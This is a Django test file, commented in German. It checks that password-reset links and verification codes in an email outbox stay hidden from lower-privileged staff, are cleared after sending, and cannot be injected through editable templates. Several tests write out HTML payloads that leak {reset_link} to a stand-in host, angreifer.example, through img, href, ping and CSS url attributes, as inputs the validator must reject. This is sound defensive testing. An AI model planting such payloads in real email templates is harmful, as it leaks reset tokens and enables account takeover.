from django.contrib.auth import get_user_model
from django.contrib.auth.models import Permission
from django.core.cache import cache
from django.test import TestCase
from django.urls import reverse

from .models import OutgoingEmail


class SensitiveOutboxContentTests(TestCase):
    """F-020: Passwort-Reset-Links dürfen weder im Admin lesbar sein noch nach Abschluss gespeichert bleiben."""

    def setUp(self):
        cache.clear()
        User = get_user_model()
        self.admin = User.objects.create_user('f020-admin', email='admin@example.org', password='Sehr-sicheres-Passwort-42',
                                              is_staff=True, is_superuser=True)
        self.support = User.objects.create_user('f020-support', email='support@example.org', is_staff=True)
        self.support.user_permissions.add(Permission.objects.get(codename='view_outgoingemail'))

    def tearDown(self):
        cache.clear()

    def request_reset(self):
        self.client.post(reverse('password_reset'), {'email': self.admin.email})
        self.client.logout()
        outgoing = OutgoingEmail.objects.get(template_key='password_reset', recipient_email=self.admin.email)
        self.assertIn('/password-reset-confirm/', outgoing.body_text)
        return outgoing

    def plain(self, **kwargs):
        return OutgoingEmail.objects.create(template_key='payment_confirmation', recipient_email='gast@example.org',
                                            subject='Zahlung', body_text='Normaler Inhalt', body_html='<p>Normaler Inhalt</p>', **kwargs)

    def test_view_only_staff_cannot_read_pending_reset_link(self):
        outgoing = self.request_reset()
        self.client.force_login(self.support)
        response = self.client.get(reverse('admin:emails_outgoingemail_change', args=[outgoing.pk]))
        self.assertEqual(response.status_code, 200)
        self.assertNotContains(response, '/password-reset-confirm/')
        self.assertNotContains(response, outgoing.body_text.split('/password-reset-confirm/')[1].split('/')[0])

    def test_reset_content_cleared_after_send(self):
        outgoing = self.request_reset()
        self.assertTrue(outgoing.mark_processing(worker_id='w1'))
        self.assertTrue(outgoing.mark_sent(worker_id='w1'))
        outgoing.refresh_from_db()
        self.assertEqual((outgoing.body_text, outgoing.body_html), ('', ''))

    def test_reset_content_cleared_after_expiry_and_final_failure(self):
        expired = self.request_reset()
        self.assertTrue(expired.mark_processing(worker_id='w1'))
        self.assertTrue(expired.mark_expired(worker_id='w1'))
        expired.refresh_from_db()
        self.assertEqual((expired.body_text, expired.body_html), ('', ''))
        OutgoingEmail.objects.all().delete()

        failing = self.request_reset()
        OutgoingEmail.objects.filter(pk=failing.pk).update(attempts=failing.max_attempts - 1)
        failing.refresh_from_db()
        self.assertTrue(failing.mark_processing(worker_id='w1'))
        self.assertTrue(failing.mark_failed_attempt('SMTP down', worker_id='w1'))
        failing.refresh_from_db()
        self.assertEqual(failing.status, OutgoingEmail.Status.FAILED)
        self.assertEqual((failing.body_text, failing.body_html), ('', ''))

    def test_cleared_reset_mail_is_not_retried_empty(self):
        outgoing = self.request_reset()
        self.assertTrue(outgoing.mark_processing(worker_id='w1'))
        self.assertTrue(outgoing.mark_expired(worker_id='w1'))
        outgoing.refresh_from_db()
        self.assertFalse(outgoing.reset_for_retry())
        outgoing.refresh_from_db()
        self.assertEqual(outgoing.status, OutgoingEmail.Status.EXPIRED)

    def test_temporary_failure_keeps_reset_content_for_retry(self):
        outgoing = self.request_reset()
        body = outgoing.body_text
        self.assertTrue(outgoing.mark_processing(worker_id='w1'))
        self.assertTrue(outgoing.mark_failed_attempt('SMTP kurz weg', worker_id='w1'))
        outgoing.refresh_from_db()
        self.assertEqual(outgoing.status, OutgoingEmail.Status.PENDING)
        self.assertEqual(outgoing.body_text, body)

    def test_regular_mail_content_kept_and_visible(self):
        outgoing = self.plain()
        self.assertTrue(outgoing.mark_processing(worker_id='w1'))
        self.assertTrue(outgoing.mark_sent(worker_id='w1'))
        outgoing.refresh_from_db()
        self.assertEqual(outgoing.body_text, 'Normaler Inhalt')
        self.client.force_login(self.support)
        response = self.client.get(reverse('admin:emails_outgoingemail_change', args=[outgoing.pk]))
        self.assertContains(response, 'Normaler Inhalt')

    def test_stale_recovery_final_failure_clears_reset_content(self):
        outgoing = self.request_reset()
        OutgoingEmail.objects.filter(pk=outgoing.pk).update(attempts=outgoing.max_attempts - 1)
        outgoing.refresh_from_db()
        self.assertTrue(outgoing.mark_processing(worker_id='w1', lease_seconds=-1))
        outgoing.refresh_from_db()
        self.assertTrue(outgoing.mark_stale_recovered(timeout_seconds=1))
        outgoing.refresh_from_db()
        self.assertEqual(outgoing.status, OutgoingEmail.Status.FAILED)
        self.assertEqual((outgoing.body_text, outgoing.body_html), ('', ''))

    def test_migration_clears_finished_reset_mails_only(self):
        from importlib import import_module
        from django.apps import apps
        finished = self.request_reset()
        OutgoingEmail.objects.filter(pk=finished.pk).update(status=OutgoingEmail.Status.SENT)
        pending = OutgoingEmail.objects.create(template_key='password_reset', recipient_email='x@example.org',
                                               subject='Reset', body_text='Link', body_html='<a>Link</a>')
        regular = self.plain(status=OutgoingEmail.Status.SENT)
        import_module('emails.migrations.0010_clear_sensitive_outbox_content').clear_sensitive_content(apps, None)
        finished.refresh_from_db(); pending.refresh_from_db(); regular.refresh_from_db()
        self.assertEqual((finished.body_text, finished.body_html), ('', ''))
        self.assertEqual(pending.body_text, 'Link')
        self.assertEqual(regular.body_text, 'Normaler Inhalt')


class PasswordResetLifetimeTests(TestCase):
    """F-020: Reset-Links gelten standardmäßig eine Stunde; die Mail läuft gleichzeitig ab."""

    def setUp(self):
        cache.clear()
        self.user = get_user_model().objects.create_user('f020-gast', email='gast@example.org', password='Sehr-sicheres-Passwort-42')

    def tearDown(self):
        cache.clear()

    def test_default_reset_timeout_is_one_hour(self):
        from django.conf import settings
        self.assertEqual(settings.PASSWORD_RESET_TIMEOUT, 3600)

    def test_reset_mail_expires_with_link(self):
        from datetime import timedelta
        from django.conf import settings
        from django.utils import timezone
        before = timezone.now()
        self.client.post(reverse('password_reset'), {'email': self.user.email})
        outgoing = OutgoingEmail.objects.get(template_key='password_reset', recipient_email=self.user.email)
        self.assertIsNotNone(outgoing.expires_at)
        lifetime = timedelta(seconds=settings.PASSWORD_RESET_TIMEOUT)
        self.assertGreaterEqual(outgoing.expires_at, before + lifetime)
        self.assertLessEqual(outgoing.expires_at, timezone.now() + lifetime)


class SecretTemplateEditingTests(TestCase):
    """Audit 2026-11, Funde 1 und 2: Vorlagen-Redakteure dürfen Reset-Links nicht abgreifen können."""

    def setUp(self):
        cache.clear()
        from django.core.management import call_command
        call_command('seed_email_templates', verbosity=0)
        User = get_user_model()
        self.admin = User.objects.create_user('a26-admin', email='root@example.org', password='Sehr-sicheres-Passwort-42',
                                              is_staff=True, is_superuser=True)
        self.editor = User.objects.create_user('a26-editor', email='editor@example.org', is_staff=True)
        for codename in ('change_emailtemplate', 'view_emailtemplate', 'view_outgoingemail', 'delete_emailtemplate'):
            self.editor.user_permissions.add(Permission.objects.get(codename=codename))

    def tearDown(self):
        cache.clear()

    def template(self, key='password_reset'):
        from .models import EmailTemplate
        return EmailTemplate.objects.get(key=key)

    def post_template(self, template, **changes):
        data = {'name': template.name, 'subject': template.subject, 'content': template.content,
                'is_active': 'on' if template.is_active else '', **changes}
        return self.client.post(reverse('admin:emails_emailtemplate_change', args=[template.pk]), data)

    def test_editor_cannot_change_secret_templates(self):
        self.client.force_login(self.editor)
        for key in ('password_reset', 'email_verification', 'email_change_verification'):
            template = self.template(key)
            response = self.post_template(template, subject='{reset_link}',
                                          content='<img src="https://angreifer.example/?{reset_link}">')
            self.assertEqual(response.status_code, 403, key)
            template.refresh_from_db()
            self.assertNotIn('angreifer', template.content)
            self.assertEqual(self.client.post(reverse('admin:emails_emailtemplate_delete', args=[template.pk]),
                                              {'post': 'yes'}).status_code, 403)
            self.assertTrue(type(template).objects.filter(pk=template.pk).exists())
        # Lesen bleibt möglich, Bearbeiten anderer Vorlagen auch.
        response = self.client.get(reverse('admin:emails_emailtemplate_change', args=[self.template().pk]))
        self.assertEqual(response.status_code, 200)
        other = self.template('payment_confirmation')
        self.assertEqual(self.post_template(other, subject='Neuer Betreff').status_code, 302)
        other.refresh_from_db()
        self.assertEqual(other.subject, 'Neuer Betreff')

    def test_editor_bulk_actions_and_list_edit_skip_secret_templates(self):
        from .models import EmailTemplate
        self.client.force_login(self.editor)
        url = reverse('admin:emails_emailtemplate_changelist')
        ids = list(EmailTemplate.objects.values_list('pk', flat=True))
        self.client.post(url, {'action': 'deactivate_templates', '_selected_action': ids})
        self.assertTrue(self.template().is_active)
        self.assertFalse(self.template('payment_confirmation').is_active)
        # list_editable: Das Häkchen einer geschützten Vorlage wird ignoriert.
        reset = self.template()
        response = self.client.get(url)
        self.assertContains(response, 'name="form-0-id"')
        rows = list(response.context['cl'].result_list)
        data = {'form-TOTAL_FORMS': len(rows), 'form-INITIAL_FORMS': len(rows), '_save': 'Speichern'}
        for i, row in enumerate(rows):
            data[f'form-{i}-id'] = row.pk
            if row.pk != reset.pk:
                data[f'form-{i}-is_active'] = 'on'
        self.client.post(url, data)
        self.assertTrue(self.template().is_active)

    def test_superuser_cannot_put_reset_link_in_subject_or_foreign_attribute(self):
        self.client.force_login(self.admin)
        template = self.template()
        response = self.post_template(template, subject='Reset {reset_link}')
        self.assertEqual(response.status_code, 200)
        self.assertIn('subject', response.context['adminform'].form.errors)
        for content in ('<img src="https://angreifer.example/?{reset_link}">',
                        '<a href="https://angreifer.example/?u={reset_link}">Reset</a>',
                        '<a href="{reset_link}" ping="https://angreifer.example/">Reset</a>',
                        '<p style="background:url(https://angreifer.example/{reset_link})">x</p>'):
            response = self.post_template(template, content=content)
            self.assertEqual(response.status_code, 200, content)
            self.assertIn('content', response.context['adminform'].form.errors, content)
        template.refresh_from_db()
        self.assertNotIn('angreifer', template.content)
        ok = self.post_template(template, content='<p><a href="{reset_link}">Neues Passwort</a><br>{reset_link}</p>')
        self.assertEqual(ok.status_code, 302)

    def test_legacy_subject_placeholder_is_not_filled_and_outbox_hides_subject(self):
        from .models import EmailTemplate
        EmailTemplate.objects.filter(key='password_reset').update(subject='Reset {reset_link}')
        self.client.post(reverse('password_reset'), {'email': self.admin.email})
        outgoing = OutgoingEmail.objects.get(template_key='password_reset', recipient_email=self.admin.email)
        self.assertNotIn('password-reset-confirm', outgoing.subject)
        self.assertIn('/password-reset-confirm/', outgoing.body_text)
        self.client.force_login(self.editor)
        listing = self.client.get(reverse('admin:emails_outgoingemail_changelist'))
        self.assertNotContains(listing, 'password-reset-confirm')
        self.assertNotContains(listing, 'Reset {reset_link}')
        detail = self.client.get(reverse('admin:emails_outgoingemail_change', args=[outgoing.pk]))
        self.assertNotContains(detail, outgoing.subject)

    def test_outbox_search_does_not_match_secret_subjects(self):
        OutgoingEmail.objects.create(template_key='email_verification', recipient_email='gast@example.org',
                                     subject='Dein Bestätigungscode: 482913', body_text='482913', body_html='482913')
        regular = OutgoingEmail.objects.create(template_key='payment_confirmation', recipient_email='g2@example.org',
                                               subject='Zahlung 482913', body_text='x', body_html='x')
        self.client.force_login(self.editor)
        response = self.client.get(reverse('admin:emails_outgoingemail_changelist'), {'q': '482913'})
        self.assertEqual([row.pk for row in response.context['cl'].result_list], [regular.pk])
        self.assertNotContains(response, 'Bestätigungscode: 482913')

    def test_verification_mail_content_cleared_after_send(self):
        outgoing = OutgoingEmail.objects.create(template_key='email_verification', recipient_email='gast@example.org',
                                                subject='Code 123456', body_text='123456', body_html='123456')
        self.assertTrue(outgoing.mark_processing(worker_id='w1'))
        self.assertTrue(outgoing.mark_sent(worker_id='w1'))
        outgoing.refresh_from_db()
        self.assertEqual((outgoing.subject, outgoing.body_text, outgoing.body_html), ('', '', ''))
